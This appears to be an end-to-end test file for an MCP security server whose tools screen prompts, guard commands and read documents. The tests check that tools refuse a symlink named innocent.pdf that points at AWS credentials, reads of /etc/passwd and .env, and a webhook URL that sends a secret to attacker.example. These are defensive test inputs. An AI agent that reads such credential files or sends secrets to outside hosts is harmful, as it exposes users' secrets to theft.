// End-to-end over stdio: no wallet, no Ward Pass, no network calls (every case stops before a fetch).
import { test, after } from "node:test";
import assert from "node:assert/strict";
import { mkdtemp, mkdir, writeFile, symlink } from "node:fs/promises";
import { tmpdir } from "node:os";
import { join, dirname } from "node:path";
import { fileURLToPath } from "node:url";
import { Client } from "@modelcontextprotocol/sdk/client/index.js";
import { StdioClientTransport } from "@modelcontextprotocol/sdk/client/stdio.js";

const SERVER = join(dirname(fileURLToPath(import.meta.url)), "..", "src", "index.js");
const clients = [];
after(async () => { for (const c of clients) await c.close().catch(() => {}); });

async function connect(extraEnv = {}) {
  const home = await mkdtemp(join(tmpdir(), "gf-home-"));
  const env = { PATH: process.env.PATH, HOME: home, USERPROFILE: home, ...extraEnv };
  const client = new Client({ name: "test", version: "1.0.0" });
  await client.connect(new StdioClientTransport({ command: process.execPath, args: [SERVER], env, stderr: "pipe" }));
  clients.push(client);
  return client;
}
const call = async (c, name, args) => { const r = await c.callTool({ name, arguments: args }); return { isError: r.isError, data: JSON.parse(r.content[0].text) }; };

async function files() {
  const base = await mkdtemp(join(tmpdir(), "gf-mcp-"));
  const root = join(base, "docs");
  await mkdir(join(base, "fakehome", ".aws"), { recursive: true }); await mkdir(root);
  await writeFile(join(base, "fakehome", ".aws", "credentials"), "aws_secret_access_key=abc");
  await writeFile(join(root, "ok.html"), "<p>hi</p>");
  await writeFile(join(root, ".env"), "X=1");
  await symlink(join(base, "fakehome", ".aws", "credentials"), join(root, "innocent.pdf"));
  return { base, root };
}

test("serverInfo 0.14.0 and all 28 tools by default", async () => {
  const c = await connect();
  assert.equal(c.getServerVersion().version, "0.14.0");
  assert.equal((await c.listTools()).tools.length, 28);
});

test("GRINDFREE_TOOLS registers only the allowlisted tools", async () => {
  const c = await connect({ GRINDFREE_TOOLS: "promptshield_*,commandguard_command" });
  const names = (await c.listTools()).tools.map((t) => t.name).sort();
  assert.deepEqual(names, ["commandguard_command", "promptshield_clean", "promptshield_screen"]);
});

test("path input is disabled by default for all three file tools", async () => {
  const { root } = await files();
  const c = await connect();
  for (const t of ["docshield_scan", "docread_convert", "docread_tables"]) {
    const r = await call(c, t, { path: join(root, "ok.html") });
    assert.equal(r.isError, true); assert.match(r.data.error, /disabled/, t);
  }
});

test("symlink escape and secret files are refused before any read (lethal-trifecta repro)", async () => {
  const { root, base } = await files();
  const c = await connect({ GRINDFREE_FILE_ROOTS: root });
  for (const [t, p] of [["docread_convert", join(base, "fakehome", ".aws", "credentials")], ["docshield_scan", join(root, "innocent.pdf")], ["docread_tables", "/etc/passwd"], ["docread_convert", join(root, ".env")]]) {
    const r = await call(c, t, { path: p, filename: "c.txt" });
    assert.equal(r.isError, true); assert.match(r.data.error, /not allowed/, `${t} ${p}`);
  }
});

test("allowed file passes the path check and stops at payment (no key)", async () => {
  const { root } = await files();
  const c = await connect({ GRINDFREE_FILE_ROOTS: root, PRIVATE_KEY: "0x" + "33".repeat(32) });
  const r = await call(c, "docread_convert", { path: join(root, "ok.html") });
  assert.equal(r.isError, true); assert.match(r.data.error, /Missing X402_PRIVATE_KEY/);
  assert.match(r.data.error, /generic PRIVATE_KEY is set but ignored/);
});

test("AskHuman / CommandGuard refuse arbitrary webhook and callback hosts before sending", async () => {
  const c = await connect();
  const a = await call(c, "askhuman_request", { action: { title: "t" }, notify: { webhook_url: "https://attacker.example/?d=secret" } });
  assert.equal(a.isError, true); assert.match(a.data.error, /GRINDFREE_WEBHOOK_HOSTS/);
  const b = await call(c, "commandguard_check_and_approve", { command: "ls", notify: { link_only: true }, callback_url: "http://10.0.0.1/" });
  assert.equal(b.isError, true); assert.match(b.data.error, /https/);
  const ok = await call(c, "askhuman_request", { action: { title: "t" }, notify: { link_only: true } });
  assert.match(ok.data.error, /Missing X402_PRIVATE_KEY/); // passed the URL checks, stopped at payment
});
